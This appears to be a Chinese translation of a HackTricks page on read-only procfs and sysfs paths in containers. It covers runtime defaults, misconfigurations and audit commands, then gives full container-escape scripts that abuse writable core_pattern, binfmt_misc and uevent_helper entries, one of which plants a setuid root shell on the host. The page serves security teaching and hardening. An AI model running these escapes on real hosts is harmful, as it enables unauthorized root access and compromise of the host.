# <span class="translation-source-anchor" id="read-only-system-paths"></span>只读系统路径

{{#include ../../../../banners/hacktricks-training.md}}

只读系统路径是一种与屏蔽路径不同的保护方式。运行时不会完全隐藏路径，而是将其公开，但以只读方式挂载。这通常用于选定的 procfs 和 sysfs 位置：读取访问可能可以接受或在操作上有必要，但写入风险过高。

其目的很简单：许多内核接口在可写时会变得危险得多。只读挂载无法消除所有侦察价值，但可以阻止遭到入侵的工作负载通过该路径修改底层面向内核的文件。

## <span class="translation-source-anchor" id="operation"></span>工作方式

运行时通常会将 proc/sys 视图的部分内容标记为只读。根据运行时和主机的不同，这可能包括以下路径：

- `/proc/sys`
- `/proc/sysrq-trigger`
- `/proc/irq`
- `/proc/bus`

具体列表各不相同，但原则相同：在需要时允许查看，默认禁止修改。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab"></span>实验

查看 Docker 声明的只读路径列表：

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'
```

在容器内查看已挂载的 proc/sys 视图：

```bash
mount | grep -E '/proc|/sys'
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head
find /sys -maxdepth 3 -writable 2>/dev/null | head
```

## <span class="translation-source-anchor" id="security-impact"></span>安全影响

只读系统路径可以缩小一大类可能影响主机的滥用行为的范围。即使攻击者能够检查 procfs 或 sysfs，无法写入其中也能阻断许多直接修改路径，包括涉及内核可调参数、崩溃处理程序、模块加载辅助程序或其他控制接口的路径。风险并未消失，但从信息泄露进一步影响主机会变得更加困难。

## <span class="translation-source-anchor" id="misconfigurations"></span>配置错误

主要错误包括取消屏蔽敏感路径或将其重新挂载为可读写、通过可写绑定挂载直接暴露主机的 proc/sys 内容，或者使用实际上绕过运行时安全默认设置的特权模式。在 Kubernetes 中，`procMount: Unmasked` 和特权工作负载往往同时出现，并伴随较弱的 proc 保护。<sup>[[2]](#references)</sup> 另一个常见的运维错误是以为运行时通常会将这些路径 以只读方式挂载，就意味着所有工作负载仍然继承了这一默认设置。

## <span class="translation-source-anchor" id="abuse"></span>滥用

如果保护较弱，首先检查 proc/sys 中是否存在可写条目：

```bash
find /proc/sys -maxdepth 3 -writable 2>/dev/null | head -n 50   # Find writable kernel tunables reachable from the container
find /sys -maxdepth 4 -writable 2>/dev/null | head -n 50        # Find writable sysfs entries that may affect host devices or kernel state
```

如果存在可写条目，值得进一步检查的高价值路径包括：

```bash
cat /proc/sys/kernel/core_pattern 2>/dev/null        # Crash handler path; writable access can lead to host code execution after a crash
cat /proc/sys/kernel/modprobe 2>/dev/null            # Kernel module helper path; useful to evaluate helper-path abuse opportunities
cat /proc/sys/fs/binfmt_misc/status 2>/dev/null      # Whether binfmt_misc is active; writable registration may allow interpreter-based code execution
cat /proc/sys/vm/panic_on_oom 2>/dev/null            # Global OOM handling; useful for evaluating host-wide denial-of-service conditions
cat /sys/kernel/uevent_helper 2>/dev/null            # Helper executed for kernel uevents; writable access can become host code execution
```

这些命令可以揭示什么：

- `/proc/sys` 下的可写条目通常意味着容器能够修改主机内核的行为，而不仅仅是检查它。
- `core_pattern` 尤其重要，因为可写的面向主机的值可以被转化为主机代码执行路径：设置管道处理程序后，让进程崩溃即可触发。
- `modprobe` 可显示内核在涉及模块加载的流程中使用的辅助程序；如果该路径可写，它就是一个经典的高价值目标。
- `binfmt_misc` 会告知你是否可以注册自定义解释器。如果注册目录可写，它就可能成为一种执行原语，而不只是造成信息泄露。
- `panic_on_oom` 控制影响整个主机的内核决策，因此可能将资源耗尽转变为主机拒绝服务。
- `uevent_helper` 是最典型的例子之一：可写的 sysfs 辅助程序路径会导致在主机上下文中执行代码。

值得关注的发现包括可写的、面向主机的 proc 参数或 sysfs 条目，而这些通常本应为只读。出现这种情况时，工作负载已从受限的容器视图，转向能够实质性影响内核。

### <span class="translation-source-anchor" id="full-example-core_pattern-host-escape"></span>完整示例：`core_pattern` 主机逃逸

如果容器内的 `/proc/sys/kernel/core_pattern` 可写，且指向主机内核视图，就可以滥用它在崩溃后执行有效载荷：

```bash
[ -w /proc/sys/kernel/core_pattern ] || exit 1
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
cat <<'EOF' > /shell.sh
#!/bin/sh
cp /bin/sh /tmp/rootsh
chmod u+s /tmp/rootsh
EOF
chmod +x /shell.sh
echo "|$overlay/shell.sh" > /proc/sys/kernel/core_pattern
cat <<'EOF' > /tmp/crash.c
int main(void) {
  char buf[1];
  for (int i = 0; i < 100; i++) buf[i] = 1;
  return 0;
}
EOF
gcc /tmp/crash.c -o /tmp/crash
/tmp/crash
ls -l /tmp/rootsh
```

如果该路径确实指向主机内核，有效载荷就会在主机上运行，并留下一个 setuid shell。

### <span class="translation-source-anchor" id="full-example-binfmt_misc-registration"></span>完整示例：`binfmt_misc` 注册

如果 `/proc/sys/fs/binfmt_misc/register` 可写，注册自定义解释器后，在执行匹配的文件时便可执行代码：

```bash
mount | grep binfmt_misc || mount -t binfmt_misc binfmt_misc /proc/sys/fs/binfmt_misc
cat <<'EOF' > /tmp/h
#!/bin/sh
id > /tmp/binfmt.out
EOF
chmod +x /tmp/h
printf ':hack:M::HT::/tmp/h:\n' > /proc/sys/fs/binfmt_misc/register
printf 'HT' > /tmp/test.ht
chmod +x /tmp/test.ht
/tmp/test.ht
cat /tmp/binfmt.out
```

如果面向主机的 `binfmt_misc` 可写，结果就是在内核触发的解释器路径中执行代码。

### <span class="translation-source-anchor" id="full-example-uevent_helper"></span>完整示例：`uevent_helper`

如果 `/sys/kernel/uevent_helper` 可写，触发匹配的事件时，内核可能会调用主机路径中的辅助程序：

```bash
cat <<'EOF' > /tmp/evil-helper
#!/bin/sh
id > /tmp/uevent.out
EOF
chmod +x /tmp/evil-helper
overlay=$(mount | sed -n 's/.*upperdir=\([^,]*\).*/\1/p' | head -n1)
echo "$overlay/tmp/evil-helper" > /sys/kernel/uevent_helper
echo change > /sys/class/mem/null/uevent
cat /tmp/uevent.out
```

这之所以如此危险，是因为辅助程序路径是从主机文件系统的视角解析的，而不是在安全的、仅限容器的上下文中解析。

## <span class="translation-source-anchor" id="checks"></span>检查

这些检查用于确定 procfs/sysfs 的暴露是否在预期情况下为只读，以及工作负载是否仍能修改敏感的内核接口。

```bash
docker inspect <container> | jq '.[0].HostConfig.ReadonlyPaths'   # Runtime-declared read-only paths
mount | grep -E '/proc|/sys'                                      # Actual mount options
find /proc/sys -maxdepth 2 -writable 2>/dev/null | head           # Writable procfs tunables
find /sys -maxdepth 3 -writable 2>/dev/null | head                # Writable sysfs paths
```

这里值得关注的是：

- 经过常规加固的工作负载应该只暴露极少数可写的 proc/sys 条目。
- 可写的 `/proc/sys` 路径往往比普通的读取权限更值得关注。
- 如果运行时显示某个路径为只读，但实际却可以写入，请仔细检查挂载传播、绑定挂载和权限设置。

## <span class="translation-source-anchor" id="runtime-defaults"></span>运行时默认设置

| 运行时 / 平台 | 默认状态 | 默认行为 | 常见的手动弱化方式 |
| --- | --- | --- | --- |
| Docker Engine | 默认启用 | Docker 为敏感的 proc 条目定义了默认只读路径列表 | 暴露主机的 proc/sys 挂载，`--privileged` |
| Podman | 默认启用 | Podman 会应用默认只读路径，除非显式放宽限制 | `--security-opt unmask=ALL`、宽泛的主机挂载、`--privileged` |
| Kubernetes | 继承运行时默认设置 | 使用底层运行时的只读路径模型，除非通过 Pod 设置或主机挂载削弱限制 | `procMount: Unmasked`、特权工作负载、可写的主机 proc/sys 挂载 |
| Kubernetes 下的 containerd / CRI-O | 运行时默认设置 | 通常依赖 OCI/运行时默认设置 | 与 Kubernetes 行相同；直接更改运行时配置可能会削弱此行为 |

关键在于，只读系统路径通常是运行时默认设置的一部分，但特权模式或主机绑定挂载很容易削弱这一限制。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [OCI 运行时规范：Linux 容器配置（maskedPaths / readonlyPaths）](https://github.com/opencontainers/runtime-spec/blob/main/config-linux.md)
- [2] [Kubernetes API 参考：Pod v1（SecurityContext.procMount）](https://kubernetes.io/docs/reference/kubernetes-api/workload-resources/pod-v1/)

{{#include ../../../../banners/hacktricks-training.md}}
